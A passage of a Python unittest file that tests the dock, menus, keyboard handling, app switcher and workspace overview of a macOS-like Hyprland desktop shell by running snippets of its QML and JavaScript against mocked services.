        ours.rename(kept)
        ours.symlink_to(kept)
        self.assertEqual(switch(True)[0], css)
        self.assertTrue(ours.is_symlink())
        self.assertEqual(switch(False), dark)
        self.assertEqual([p.name for p in (home / ".config/gtk-3.0").iterdir() if ".new" in p.name], [])
        # A home that has what we install already holds every key the shell writes, or each update would write it again.
        for name in ("gtk-3.0/settings.ini", "gtk-4.0/settings.ini"):
            self.assertEqual((home / ".config" / name).read_text(), (REPO / "config" / name).read_text(), name)
        shutil.rmtree(home / "theme/MacTahoe-Light")
        self.assertEqual(switch(True)[0], dark[0], "a theme that is not there would leave no theme at all")

    def folder(self, files):
        folder = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, folder, True)
        for name, text in files.items():
            (folder / name).parent.mkdir(parents=True, exist_ok=True)
            (folder / name).write_text(text)
        return folder

    def test_the_shell_alone_tells_them(self):
        told = [path.name for path in (REPO / "overlay").rglob("*.qml") if re.search(r"Theme\.appliesToApps\s*=\s*true", path.read_text(encoding="utf-8"))]
        self.assertEqual(told, ["shell.qml"])


def library(path, name):
    """A QML library file as an object with its functions."""
    source = (REPO / "overlay" / path).read_text(encoding="utf-8").replace(".pragma library", "", 1)
    return f"const {name} = (() => {{ {source}\nreturn {{{', '.join(re.findall(r'^function (\w+)', source, re.M))}}} }})();\n"


class DockClicks(unittest.TestCase):
    """tahoedock/DockPolicy.js: which window a click on an icon brings."""
    def ask(self, expression):
        return run_qml(library("tahoedock/DockPolicy.js", "Policy")
                       + "const w = (address, ws, focusOrder, more) => Object.assign({address, ws, focusOrder, wsName: String(ws)}, more), names = list => list.map(x => x.address).join('');", expression)

    def test_a_window_on_this_space_comes_first(self):
        windows = "[w('a', 2, 0), w('b', 1, 5), w('c', 1, 3)]"
        self.assertEqual(self.ask(f"[[1], [2], [3], [1, 2]].map(spaces => names(Policy.nearest({windows}, spaces)))"), ["cb", "a", "acb", "acb"])
        staged = "[w('a', 2, 0), w('b', -95, 1, {wsName: 'special:qistage_1'}), w('m', -98, 2, {wsName: 'special:minimized'})]"
        self.assertEqual(self.ask(f"[[1], [3]].map(spaces => names(Policy.nearest({staged}, spaces)))"), ["b", "ab"], "beside the stage is here too, and reachable from other Spaces; minimized is nowhere")
        self.assertEqual(self.ask("names(Policy.nearest([w('m', -98, 2, {wsName: 'special:minimized'})], [1]))"), "")

    def test_the_icon_of_the_app_in_front_goes_on_to_the_next_space(self):
        windows = "[w('a', 1, 0), w('b', 1, 4), w('c', 2, 5), w('d', 2, 2), w('e', 4, 1)]"
        on = lambda windows, space, active: self.ask(f"names(Policy.onward({windows}, [{space}], '{active}'))")
        self.assertEqual(on(windows, 1, "a"), "dc", "the next Space, its last used window first")
        self.assertEqual(on("[w('a', 1, 2), w('b', 2, 0), w('e', 4, 1)]", 2, "b"), "e")
        self.assertEqual(on("[w('a', 1, 2), w('b', 2, 1), w('e', 4, 0)]", 4, "e"), "a", "and from the last one to the first")
        self.assertEqual(on("[w('a', 1, 0), w('b', -95, 1, {wsName: 'special:qistage_2'})]", 1, "a"), "b", "includes Stage Manager-parked windows on other Spaces")
        self.assertEqual(on(windows, 1, "x"), "ab", "another app is in front: its windows here")
        self.assertEqual(on("[w('a', 1, 0), w('b', 1, 4)]", 1, "a"), "ab", "it is on this Space only")
        self.assertEqual(on("[w('a', 1, 0), w('m', -98, 1, {wsName: 'special:minimized'})]", 1, "a"), "a")

    def test_what_the_setting_says(self):
        code = "const put = x => /^special:minimized/.test(x.wsName), here = [w('b', 1, 1), w('a', 1, 0)], away = [w('m', -98, 3, {wsName: 'special:minimized'}), w('n', -98, 2, {wsName: 'special:minimized'})], " \
            + "told = (action, windows, active) => { const d = Policy.choose(action, windows, active, put); return d.op + (d.target ? ' ' + d.target.address : '') };"
        ask = lambda expression: self.ask(f"(() => {{ {code} return {expression} }})()")
        self.assertEqual(ask("['default', 'focus', 'new'].map(action => told(action, here.concat(away), 'a'))"), ["bring", "bring", "new"])
        self.assertEqual(ask("[told('toggle', here, 'a'), told('toggle', here, 'x')]"), ["minimize a", "bring"])
        self.assertEqual(ask("[told('restore', here.concat(away), 'a'), told('restore', here, 'a')]"), ["window n", "bring"], "the last one that was minimized")
        self.assertEqual(ask("[told('cycle', here, 'a'), told('cycle', here, 'b'), told('cycle', here, 'x'), told('cycle', [here[0]], 'b')]"), ["window b", "window a", "bring", "bring"])

    def test_one_icon_can_stand_for_two_apps(self):
        code = "const whose = x => ({code: 'code', insiders: 'code-insiders'})[x.cls] || '', all = [w('a', 1, 0, {cls: 'code'}), w('b', 1, 1, {cls: 'insiders'}), w('c', 1, 2, {cls: 'electron'})]; return "
        ask = lambda expression: self.ask(f"(() => {{ {code + expression} }})()")
        self.assertEqual(ask("[names(Policy.belonging(all, 'code', whose, true)), names(Policy.belonging(all, 'code-insiders', whose, false))]"), ["a", "b"])
        self.assertEqual(ask("names(Policy.belonging([all[1]], 'code', whose, true))"), "", "only the other app is open")
        self.assertEqual(ask("[true, false].map(icon => names(Policy.belonging([all[2]], 'code', whose, icon)))"), ["c", ""], "its class does not say what it is: the icon does")


class DockStarts(unittest.TestCase):
    """tahoedock/TahoeDockSurface.qml: which application an icon is, and one that was started and has no window yet."""
    def ask(self, steps):
        code = library("tahoedock/DockPolicy.js", "Policy") + """let time = 1e6; Date.now = () => time;
            const log = [], installed = {'brave-browser': {id: 'brave-browser', startupClass: 'brave-browser'}, code: {id: 'code', startupClass: 'Code'}, 'code-insiders': {id: 'code-insiders', startupClass: ''}, slack: {id: 'slack', startupClass: ''}};
            const DesktopEntries = {heuristicLookup: name => installed[String(name).toLowerCase()] || null}, RunningApps = {expect: name => log.push('expect ' + name)}, raising = {entry: null, panels: 0, restart() { log.push('later') }};
            const w = (address, cls) => ({address, cls, ws: 1, focusOrder: 1}), app = (key, ...instances) => ({kind: 'app', key, cmd: key, instances});
            const scope = {starting: {}, entries: [app('brave'), {kind: 'separator'}, app('code', w('a', 'code-insiders')), app('slack', w('s', 'electron')), {kind: 'app', key: 'minimized-0x1', instances: [w('m', 'Brave-browser')]}],
                controller: {pinnedApps: [{cmd: 'brave', icon: 'brave-browser'}, {cmd: 'code', icon: '/home/me/code.png'}], pinnedKey: pin => pin.cmd},
                bringNow() { log.push('bring ' + raising.entry.instances.map(x => x.address)) }, launchApplication: entry => log.push('start ' + entry.key)}, root = scope;
            with (scope) { """ + qml("tahoedock/TahoeDockSurface.qml", "desktopOf", "noteStart", "expectWindow", "settleStarts", "launchOnce", "raiseRunning") + "}\n" \
            + "const brave = scope.entries[0], code = scope.entries[2];\n"
        return run_qml(code, f"(() => {{ with (scope) {{ {steps} }} }})()")

    def test_which_application_an_icon_is(self):
        self.assertEqual(self.ask("return scope.entries.filter(e => e.kind === 'app').map(e => desktopOf(e)?.id || '')"), ["brave-browser", "code", "slack", ""])

    def test_a_second_click_does_not_start_it_twice(self):
        self.assertEqual(self.ask("launchOnce(brave); time += 3000; settleStarts(); launchOnce(brave); return log"), ["expect brave-browser", "start brave"])
        self.assertEqual(self.ask("launchOnce(brave); brave.instances.push(w('b', 'brave-browser')); settleStarts(); return scope.starting"), {}, "its window is there")
        self.assertEqual(self.ask("launchOnce(brave); time += 11000; settleStarts(); launchOnce(brave); return log.filter(x => x.startsWith('start'))"), ["start brave", "start brave"], "nothing came of it")

    def test_spotlight_finds_the_windows_of_an_app(self):
        raised = lambda name, before="": self.ask(f"{before}; return [raiseRunning(installed['{name}']), log]")
        self.assertEqual(raised("code-insiders"), [True, ["bring a"]], "behind the icon of another app")
        self.assertEqual(raised("code"), [False, ["expect code"]], "only the other app is open")
        self.assertEqual(raised("code", "code.instances.push(w('b', 'Code'))"), [True, ["bring b"]])
        self.assertEqual(raised("slack"), [True, ["bring s"]], "Electron does not say what it is")
        self.assertEqual(raised("brave-browser", "scope.entries.pop()"), [False, ["expect brave-browser"]])
        self.assertEqual(raised("brave-browser", "scope.entries.pop(); noteStart(brave)"), [True, ["expect brave-browser"]], "it is starting already")
        self.assertEqual(raised("brave-browser", "raising.panels = 1"), [True, ["later"]], "once the panel is gone")

    def test_not_installed_only_clears_its_own_starting_key(self):
        code = "const notified = [], Quickshell = {execDetached: cmd => notified.push(cmd)}, I18n = {tr: s => ({arg: v => s.replace('%1', v)})};\n" \
            + "const scope = {starting: {a: 100, b: 200}}, root = scope;\n" \
            + "with (scope) { " + qml("tahoedock/TahoeDockSurface.qml", "notInstalled") + " }\n"
        self.assertEqual(run_qml(code, "(scope.notInstalled('b', 'Ghost'), [Object.keys(scope.starting), notified.length])"), [["a"], 1])

    def test_click_boxes_coalesce_without_starvation_and_exact_edges(self):
        code = "const writes = [], file = {setText: t => writes.push(t)}, writing = {running: false, starts: 0, start() { this.running = true; this.starts++ }, fire() { this.running = false; scope.flush() }};\n" \
            + "const scope = {taken: {}, dirty: false, scale: 1.2}, root = scope;\n" \
            + "with (scope) { " + qml("services/ClickBoxes.qml", "put", "flush") + " }\n"
        out = run_qml(code, """(() => {
            scope.put('a', 'qs-island', 'eDP-1', [{x: 10.6, y: 0, width: 10.6, height: 10}]);
            const starts1 = writing.starts;
            // Identical integer result does not re-dirty or restart.
            scope.put('a', 'qs-island', 'eDP-1', [{x: 10.6, y: 0, width: 10.6, height: 10}]);
            // Continuous animation updates while timer is running do not restart or starve it.
            scope.put('b', 'quickshell:dock', 'eDP-1', [{x: 0, y: 0, width: 100, height: 50}]);
            const starts2 = writing.starts;
            writing.fire();
            // Zero-size box is skipped and clears entry.
            scope.put('a', 'qs-island', 'eDP-1', [{x: 0, y: 0, width: 0, height: 10}]);
            writing.fire();
            return [starts1, starts2, writes];
        })()""")
        self.assertEqual(out[0], 1)
        self.assertEqual(out[1], 1, "does not restart timer during continuous updates")
        # 10.6*1.2 = 12.72 -> floor=12; (10.6+10.6)*1.2 = 25.44 -> ceil=26 -> width = 26-12 = 14
        self.assertIn("qs-island\teDP-1\t12\t0\t14\t12\n", out[2][0])
        self.assertIn("quickshell:dock\teDP-1\t0\t0\t120\t60\n", out[2][0])
        self.assertEqual(out[2][1], "quickshell:dock\teDP-1\t0\t0\t120\t60\n")


class DockMenuItems(unittest.TestCase):
    """tahoedock/DockMenuModel.js"""
    def menu(self, context):
        return run_qml(library("tahoedock/DockMenuModel.js", "Menu") + "const w = (address, wsName, more) => Object.assign({address, wsName, title: address, focusOrder: 1}, more);\n",
                       f"Menu.build({context}).map(i => i.separator ? '-' : (i.enabled ? '' : 'no ') + i.label)")

    def test_hide_and_show(self):
        last = lambda windows: self.menu(f"{{key: 'mail', name: 'Mail', windows: [{windows}]}}")[-2]
        self.assertEqual(last("w('0xa', '1')"), "Hide")
        self.assertEqual(last("w('0xa', 'special:hidden_mail', {hidden: true})"), "Show")
        self.assertEqual(last("w('0xa', 'special:hidden_mail', {hidden: true}), w('0xb', 'special:hidden_qimin_1_1')"), "Show", "minimized before it was hidden")
        self.assertEqual(last("w('0xa', 'special:hidden_mail', {hidden: true}), w('0xb', '2')"), "Hide", "a window has opened since")
        self.assertEqual(last("w('0xa', 'special:minimized')"), "no Hide", "there is nothing to hide")

    def test_the_icon_of_a_minimized_window_is_that_windows(self):
        self.assertEqual(self.menu("{mode: 'window', key: 'minimized-0xa', name: 'Notes.txt', windows: [w('0xa', 'special:hidden_qimin_1_1')]}"), ["0xa", "-", "Close Window"])


class DockMenuShow(unittest.TestCase):
    def test_every_window_comes_back_to_its_own_space(self):
        code = library("tahoedock/DockMenuModel.js", "MenuModel") + "const log = [], tahoeSurface = {focusWindow: a => log.push('focus ' + a)}, Hyprland = {focusedWorkspace: {id: 9}}, Quickshell = {execDetached: c => log.push('restore ' + c[c.length - 1]), shellDir: ''};\n" \
            + "const root = {hiddenDestinations: {'0xa': 2, '0xb': 3}, dispatchLua: s => log.push(s.replace(/\\s/g, ''))}, dockRoot = root;\n" + qml("ui/dock/Dock.qml", "bringBack", "unhideWindows", "cycleWindow", "showWindow") \
            + "const w = (address, focusOrder, wsName, more) => Object.assign({address, focusOrder, wsName, ws: -98, hidden: true, cls: 'mail'}, more);\n"
        code += "root.menuInstances = [w('0xa', 2, 'special:hidden_mail'), w('0xb', 1, 'special:hidden_mail', {cls: 'mail-2'}), w('0xc', 3, 'special:hidden_mail'), w('finder-minimized:1', 4, '')];\n"
        moves = [step for a, ws in (("0xa", 2), ("0xb", 3), ("0xc", 9)) for step in
                 (f'hl.dsp.window.move({{workspace={ws},window="address:{a}",follow=false}})', f'hl.dsp.window.tag({{tag="-quickintosh-hidden",window="address:{a}"}})')]
        self.assertEqual(run_qml(code, "(root.unhideWindows(), log)"), [*moves, "focus 0xb"], "what was minimized before stays so")
        self.assertEqual(run_qml(code, "(root.menuInstances = root.menuInstances.slice(3), root.unhideWindows(), log)"), ["restore finder-minimized:1"])
        self.assertEqual(run_qml(code, "(root.cycleWindow('mail', [w('0xa', 1, '2', {ws: 2, hidden: false})]), log)"), ["focus 0xa"])
        # One window of a hidden application, by its name in the menu: all of its windows, and no others.
        self.assertEqual(run_qml(code, "(root.showWindow(root.menuInstances[0], root.menuInstances.slice(0, 3)), log)"), [*moves[:2], *moves[4:], "focus 0xa"])

    def test_open_menu_flushes_pending_refresh_and_updates_hide_row_live(self):
        code = "const log = [], _fullscreenMenuClose = {stop() { log.push('stop-fs') }}, _eventRefreshTimer = {running: true, stop() { this.running = false; log.push('stop-ev') }};\n" \
            + "const dockRoot = {refreshWindows() { log.push('refresh') }}, root = dockRoot;\n" + qml("ui/dock/Dock.qml", "openContextMenu")
        self.assertEqual(run_qml(code, "(dockRoot.openContextMenu(10, 20, 'Mail', 'mail', [], ''), log)"), ["stop-fs", "stop-ev", "refresh"])
        # DockMenu updates its Hide/Show item in place for app tiles, and never clobbers a minimized window tile's menuInstances.
        sync_code = library("tahoedock/DockMenuModel.js", "Model") + "const menu = {active: true, entry: null, items: [], controller: {menuInstances: []}, surface: {entries: []}}, root = menu;\n" \
            + qml("tahoedock/DockMenu.qml", "syncLiveApp")
        self.assertEqual(run_qml(sync_code, """(() => {
            const wOpen = {address: '0xa', wsName: '1', hidden: false}, wMin = {address: '0xb', wsName: 'special:minimized', hidden: false};
            menu.surface.entries = [
                {kind: 'app', key: 'mail', instances: [wOpen, wMin]},
                {kind: 'app', window: true, key: 'mail', instances: [wMin]},
            ];
            menu.entry = {kind: 'app', key: 'mail', instances: [{address: '0xa', wsName: 'special:hidden_mail', hidden: true}]};
            menu.controller.menuInstances = menu.entry.instances;
            menu.items = [Model.item('overview', 'Show All Windows'), Model.item('show', 'Show'), Model.item('quit', 'Quit')];
            menu.syncLiveApp();
            const appRes = [menu.items.map(i => i.id), menu.controller.menuInstances.length];
            // Minimized window tile with the same key must keep its single-window menuInstances untouched.
            menu.entry = {kind: 'app', window: true, key: 'mail', instances: [wMin]};
            menu.controller.menuInstances = [wMin];
            menu.items = [Model.item('window', 'Inbox', {value: '0xb'}), Model.item('quit', 'Close Window')];
            menu.syncLiveApp();
            return [appRes, menu.items.map(i => i.id), menu.controller.menuInstances.map(w => w.address)];
        })()"""), [[["overview", "hide", "quit"], 2], ["window", "quit"], ["0xb"]])
        src = (REPO / "overlay/tahoedock/DockMenu.qml").read_text(encoding="utf-8")
        self.assertIn("enabled: menu.active && !!menu.entry && menu.entry.kind === 'app' && !menu.entry.window", src)
        self.assertIn("Array.from(controller.menuInstances || target.instances || [])", src)

    def test_global_menu_waits_for_workspace_focus_to_settle(self):
        code = "const DesktopFiles = {desktopFocused: false, clicked: false}, focusRefresh = {running: false, restart() { this.running = true }};\n" \
            + "const root = {workspaceSettling: true, currentWindowVisible: false};\n" \
            + qml("ui/topbar/menubar/globalmenu/GlobalMenuService.qml", "syncDesktopFocus")
        # While settling across a workspace switch, stale !currentWindowVisible must not grab desktop focus.
        self.assertEqual(run_qml(code, "(root.syncDesktopFocus(), DesktopFiles.desktopFocused)"), False)
        # Once settled on an empty Space, desktop focus activates; on an occupied Space it stays false.
        self.assertEqual(run_qml(code, "(root.workspaceSettling = false, root.syncDesktopFocus(), DesktopFiles.desktopFocused)"), True)
        self.assertEqual(run_qml(code, "(root.workspaceSettling = false, root.currentWindowVisible = true, DesktopFiles.desktopFocused = true, root.syncDesktopFocus(), DesktopFiles.desktopFocused)"), False)
        src = (REPO / "overlay/ui/topbar/menubar/globalmenu/GlobalMenuService.qml").read_text(encoding="utf-8")
        self.assertIn("root.workspaceSettling=true", src)
        self.assertIn("if(!focusRefresh.running && root.workspaceSettling){root.workspaceSettling=false;root.syncDesktopFocus()}", src)


class DockByKeyboard(unittest.TestCase):
    """tahoedock/TahoeDockSurface.qml: Control-F3, then the arrow keys."""
    def ask(self, steps, position="bottom"):
        keys = "Escape Up Down Left Right Tab Backtab Home End Menu F10 Return Enter Space A ShiftModifier ControlModifier AltModifier MetaModifier Meta Super_L Super_R Alt".split()
        code = (REPO / "overlay/components/MenuKeys.js").read_text(encoding="utf-8").replace(".pragma library", "") \
            + "\nconst MenuKeys = {step}, root = {}, log = [], Qt = {" + ", ".join(f"Key_{k}: {1 << i}, {k}: {1 << i}" for i, k in enumerate(keys)) + "};\n" \
            + "const app = name => ({kind: 'app', key: name, name}), hideDelay = {stop() {}, restart() {}}, keyPress = {restart() { log.push('open ' + this.entry.name + ' ' + this.modifiers) }}, Panels = {spotlightOpened: false, anyOpened: false, aboutOpened: false}, MenuCoordinator = {owner: null}, WorkspaceOverviewState = {opened: false}, WindowManager = {keysFrom: ''}, Hyprland = {usingLua: true, focusedWorkspace: {id: 1}, dispatch: s => log.push(s)}, keyBack = {on: false, restart() { this.on = true }, stop() { this.on = false }};\n" \
            + "const scope = {keyIndex: -1, keyItem: '', keyHome: null, trashConfirm: false, clearRecentConfirm: false, revealed: false, stackOpen: false, stackPending: false, dockDragging: false, controller: {menuVisible: false, focusedAddress: '0xa1'}, options: {position: '%s'}, vertical: %s,\n" % (position, str(position != "bottom").lower()) \
            + " entries: [app('Finder'), app('Mail'), {kind: 'separator'}, app('\u00c9dition'), {kind: 'stack', path: '/d', name: 'Downloads'}, {kind: 'pin', name: 'Pin'}], label: e => e.name, menu: (e, i) => log.push('menu ' + e.name + ' ' + i)};\n" \
            + "with (scope) { " + qml("tahoedock/TahoeDockSurface.qml", "entryId", "keyTo", "keyStep", "takeKeys", "leaveKeys", "giveKeysBack", "keepKeys", "openAt", "pressed") \
            + " var {entryId, keyTo, keyStep, takeKeys, leaveKeys, giveKeysBack, keepKeys, openAt, pressed} = root }\n" \
            + "const at = () => scope.keyIndex < 0 ? '' : scope.entries[scope.keyIndex].name, go = (...keys) => keys.map(k => { pressed(Qt['Key_' + k], 0, '', false); return at() });"
        return run_qml(code, f"(() => {{ {steps} }})()")

    def test_arrows_skip_separators_and_go_round(self):
        self.assertEqual(self.ask("takeKeys(); return [at(), ...go('Right', 'Right', 'Left', 'Home', 'Left', 'Tab', 'End', 'Backtab')]"),
                         ["Finder", "Mail", "\u00c9dition", "Mail", "Finder", "Pin", "Finder", "Pin", "Downloads"])
        self.assertEqual(self.ask("takeKeys(); return go('Down', 'Up', 'Left')", "right"), ["Mail", "Finder", ""])

    def test_menu_open_and_leave(self):
        self.assertEqual(self.ask("takeKeys(); go('Right', 'Up'); takeKeys(); go('Right'); pressed(Qt.Key_Return, Qt.ShiftModifier, '', true); const held = at(); pressed(Qt.Key_Return, Qt.ShiftModifier, '', false);"
                                  "takeKeys(); go('End', 'Up'); const pin = at(); go('Escape'); return [log, held, pin, at()]"),
                         [["menu Mail 1", "open Mail %d" % (1 << 15)], "Mail", "Pin", ""])
        self.assertEqual(self.ask("scope.controller.menuVisible = true; takeKeys(); return at()"), "", "an open menu has the keys")
        self.assertEqual(self.ask("takeKeys(); takeKeys(); return at()"), "", "the same shortcut leaves")

    def test_not_while_something_else_has_the_keys(self):
        for busy in ("Panels.anyOpened", "MenuCoordinator.owner", "WorkspaceOverviewState.opened", "scope.trashConfirm", "scope.clearRecentConfirm"):
            self.assertEqual(self.ask(f"{busy} = true; takeKeys(); return at()"), "", busy)
        self.assertEqual(self.ask("Panels.anyOpened = Panels.aboutOpened = true; takeKeys(); return at()"), "Finder", "About is a window")

    def test_command_leaves_for_its_shortcut(self):
        for key in ("Meta", "Super_L", "Alt"):
            self.assertEqual(self.ask(f"takeKeys(); return [pressed(Qt.Key_{key}, 0, '', false), at(), keyBack.on]"), [False, "", False], key)

    def test_the_window_gets_the_keyboard_back(self):
        source = (REPO / "overlay/tahoedock/TahoeDockSurface.qml").read_text(encoding="utf-8")
        back = re.search(r"id:keyBack;interval:80\n  onTriggered:{(.*?)\n  }\n", source, re.S)[1].replace("root.keyHome", "scope.keyHome")
        back = f"const back = () => {{ if (keyBack.on) {{ {back} }} }};"
        wanted = ['hl.dsp.focus({window="address:0xa1"})']
        # The Dock has the keyboard by then, no window.
        self.assertEqual(self.ask(back + "takeKeys(); scope.controller.focusedAddress = ''; go('Escape'); back(); return log"), wanted)
        self.assertEqual(self.ask(back + "takeKeys(); takeKeys(); back(); return log"), wanted, "the same shortcut")
        self.assertEqual(self.ask(back + "takeKeys(); Hyprland.focusedWorkspace = {id: 2}; go('Escape'); back(); return log"), [], "not from another Space")
        self.assertEqual(self.ask(back + "takeKeys(); go('Escape'); Hyprland.focusedWorkspace = {id: 2}; back(); return log"), wanted, "the pointer is on another display")
        self.assertEqual(self.ask(back + "scope.controller.focusedAddress = ''; takeKeys(); go('Escape'); back(); return log"), [], "an empty desktop")
        self.assertEqual(self.ask(back + "takeKeys(); leaveKeys(); back(); return log"), [], "a click elsewhere")

    def test_the_grab_comes_after_the_keyboard(self):
        """Hyprland ends every grab when a panel asks for the keyboard."""
        source = (REPO / "overlay/tahoedock/TahoeDockSurface.qml").read_text(encoding="utf-8")
        self.assertIn("HyprlandFocusGrab{active:root.keysGrabbed;", source)
        # By the clock it came too early on a busy machine.
        self.assertIn("readonly property bool keysHere:keyIndex>=0 && keyArea.keyed", source)
        self.assertIn("readonly property bool replyKeyed: win.replying && keyArea.keyed", (REPO / "overlay/rosa/overlays/IslandWindow.qml").read_text())

    def test_letters(self):
        self.assertEqual(self.ask("takeKeys(); const a = pressed(Qt.Key_A, 0, '\u00e9', false), one = at(); pressed(Qt.Key_A, 0, 'x', false); const none = at(); return [a, one, none, pressed(Qt.Key_A, Qt.ControlModifier, 'm', false), at()]"),
                         [True, "\u00c9dition", "\u00c9dition", False, "\u00c9dition"])

    def test_items_that_come_and_go(self):
        self.assertEqual(self.ask("takeKeys(); go('Right'); scope.entries = [app('New'), ...scope.entries]; keepKeys(); const moved = at(); scope.entries = scope.entries.filter(e => e.name !== 'Mail'); keepKeys();"
                                  "const gone = at(); scope.entries = []; keepKeys(); return [moved, gone, scope.keyIndex]"), ["Mail", "\u00c9dition", -1])


class PluginMenu(unittest.TestCase):
    def test_the_chosen_row_stays_the_same(self):
        code = "const root = {}, scope = {keyboardIndex: 1, activeMenuItems: [{kind: 'header'}, {label: 'one', command: 'a'}]};\nwith (scope) { " + qml("ui/topbar/statusarea/MenuBarExtras.qml", "takeItems") + " }"
        self.assertEqual(run_qml(code, "(() => { root.takeItems([{label: 'new', command: 'b'}, null, {label: 'one', command: 'a'}]); const moved = scope.keyboardIndex; root.takeItems([{label: 'new'}]); return [moved, scope.keyboardIndex, scope.activeMenuItems.length] })()"), [2, -1, 1])


class AppSwitcher(unittest.TestCase):
    def test_a_held_shortcut_chooses_what_a_tap_does(self):
        code = "const none = {restart() {}}, revealTimer = none, idleTimer = none, Hyprland = {refreshToplevels() {}}, ToplevelManager = {activeToplevel: 1}, WindowManager = {keysFrom: ''}, root = {};\n" \
            + qml("ui/switcher/WindowSwitcher.qml", "normalize", "step") + "\nconst at = (classes, by, pad) => { root.opened = false; root.fromController = pad; root.build = () => [...classes].map((cls, n) => ({handle: n + 1, cls, addr: ''})); by.forEach(root.step); return root.index };"
        self.assertEqual(run_qml(code, "[at('aab', [1]), at('aab', [1, 1]), at('aaa', [1]), at('abc', [1]), at('aab', [-1]), at('aab', [1], true), at('a', [1])]"), [2, 0, 1, 1, 2, 1, 0])

    def test_hiding_in_the_panel_is_the_same_as_cmd_h(self):
        code = "const log = [], Quickshell = {execDetached: c => log.push(c)}, root = {opened: true, index: 0, apps: [{addr: '0xa1'}], removeApplication: t => log.push('removed'), windowsOf: () => [{address: 'a1', ws: '1'}, {address: 'b2', ws: 'special:minimized'}], workspaceName: w => w.ws};\n" \
            + qml("ui/switcher/WindowSwitcher.qml", "normalize", "hideSelected")
        command, removed = run_qml(code, "(root.hideSelected(), log)")
        self.assertEqual((command[:2], removed), (["hyprctl", "eval"], "removed"))
        self.assertRegex(command[2], r'^if MACOS_APP and MACOS_APP.hide then MACOS_APP.hide\("0xa1"\) else .*address:0xa1.* end$')
        self.assertNotIn("b2", command[2])
        command, _ = run_qml(code, "(root.apps = [{addr: ''}], root.hideSelected(), log)")
        self.assertTrue(command[2].startswith("hl.dispatch("))


class SwitcherFromTheDock(unittest.TestCase):
    def test_the_first_step_leaves_the_window_in_use(self):
        code = "const none = {restart() {}}, revealTimer = none, idleTimer = none, Hyprland = {refreshToplevels() {}}, one = {}, two = {}, ToplevelManager = {activeToplevel: null}, WindowManager = {keysFrom: ''}, root = {};\n" \
            + qml("ui/switcher/WindowSwitcher.qml", "normalize", "step", "activeChanged") + "\nroot.track = () => {}; root.build = () => [{handle: one, addr: root.normalize('0xa1')}, {handle: two, addr: root.normalize('0xa2')}];" \
            + "const settleTimer = {running: true}, first = (from, active, by) => { root.opened = false; WindowManager.keysFrom = from; ToplevelManager.activeToplevel = active; root.step(by); return root.index };"
        self.assertEqual(run_qml(code, "[first('0xa1', null, 1), first('0xa1', null, -1), first('', null, 1), first('0xa2', null, 1), first('', one, 1), first('0xa1', two, 1)]"), [1, 1, 0, 0, 1, 0])
        self.assertEqual(run_qml(code, "(() => { WindowManager.keysFrom = 'a'; root.activeChanged(); const kept = WindowManager.keysFrom; ToplevelManager.activeToplevel = one; root.activeChanged(); return [kept, WindowManager.keysFrom] })()"), ["a", ""])


class MissionControl(unittest.TestCase):
    def test_a_removed_space_stays_on_its_display(self):
        source = (REPO / "overlay/workspaceoverview/OverviewModel.js").read_text(encoding="utf-8")
        code = "\n".join(line for line in source.splitlines() if not line.startswith("."))
        rows = "const row = (id, monitor) => ({key: String(id), id, windows: monitor === undefined ? [] : [{monitor}]}), rows = [row(1, 0), row(2, 1), row(3, 1), row(4, 0), row(5)], to = id => neighbor(rows, String(id))?.id;"
        self.assertEqual(run_qml(code + "\n" + rows, "[to(1), to(2), to(3), to(4), to(5), to(9) ?? null, neighbor([row(7, 1)], '7'), neighbor([row(1, 0), row(2), row(3, 1), row(4, 0)], '3').id]"),
                         [4, 3, 2, 1, 4, None, None, 2])

    def test_its_display_goes(self):
        source = (REPO / "overlay/services/WorkspaceOverviewState.qml").read_text(encoding="utf-8")
        line = re.search(r'if \([^\n]*"monitorremoved"[^\n]*', source)[0]
        code = "const log = [], root = {opened: true, output: 'DP-1', leaveThen: a => log.push(a), close: () => log.push('close')}, gone = data => { const event = {name: 'monitorremoved', data}; " + line + "\n};"
        self.assertEqual(run_qml(code, "(() => { gone('DP-2'); gone('DP-1'); root.opened = false; gone('DP-1'); return log })()"), [None], "and the other display keeps its Space")

    def test_a_shortcut_to_another_space_is_not_taken_back(self):
        code = "const asked = [], root = {opened: true, output: 'DP-1', leaveThen: then => root.then = then, targetOn: () => root.space, focusWorkspace: id => asked.push(id)};" \
            " const opened = true, output = 'DP-1', targetOn = root.targetOn, leaveThen = root.leaveThen, focusWorkspace = root.focusWorkspace; let closedHere = %s; root.space = 1;\n" + qml("services/WorkspaceOverviewState.qml", "close")
        self.assertEqual([run_qml(code % closed, "(root.close(), root.space = 2, root.then(), asked)") for closed in ("false", "true")], [[], [1]])


    def model(self, expression):
        """OverviewModel.js; the list of Spaces itself is made by a file of Quickintosh."""
        source = "\n".join(line for line in (REPO / "overlay/workspaceoverview/OverviewModel.js").read_text(encoding="utf-8").splitlines() if not line.startswith("."))
        policy = "const Policy = {occupied: all => all, same: (a, b) => a.id === b.id, ordered: rows => rows, model: (all, now) => " \
            "[...new Set(all.map(c => c.workspace.id))].map(id => ({id, key: String(id), name: String(id), active: id === now.id}))};\n"
        return run_qml(policy + source, expression)

    def test_a_full_screen_window_while_another_display_is_in_use(self):
        window = lambda address, space, full, rank: {"address": address, "class": address, "title": "", "workspace": {"id": space, "name": str(space)}, "fullscreen": full, "focusHistoryID": rank}
        shown = lambda *windows: self.model(f"spaces({json.dumps(windows)}, {{id: 1, name: '1'}}, [], []).filter(r => r.active).map(r => r.key)")
        other, never = window("other", 5, 0, 0), window("never", 1, 0, -1)
        plain = shown(window("w", 1, 0, 1), window("f", 1, 2, 2), other, never)
        self.assertEqual(shown(window("w", 1, 0, 2), window("f", 1, 2, 1), other, never), ["full:f"])
        self.assertEqual(len(plain), 1)
        self.assertNotIn("full:", plain[0])
        self.assertEqual(shown(window("g", 1, 2, 3), window("f", 1, 2, 1), other), ["full:f"])

    OVERVIEW = "const log = [], SettingsPreferences = {locked: false}, GlassTracker = {inventoryUsers: 0, snapshotSerial: 0, workspaceInventory: {clients: []}, captureSnapshot: () => 7};" \
        "const root = {opened: false, pending: null, closedHere: false}, leave = {running: false, restart() { this.running = true; log.push('wait ' + root.opened) }, stop() { this.running = false; log.push('stop ' + root.opened) }};\n"

    def test_an_action_waits_only_for_a_picture_that_is_there(self):
        code = self.OVERVIEW + "with (root) { " + qml("services/WorkspaceOverviewState.qml", "leaveThen") + " }"
        self.assertEqual(run_qml(code, "(root.leaveThen(() => log.push('done')), log)"), ["done"])
        # Stage Manager follows `opened || leaving`: it may not be false in between.
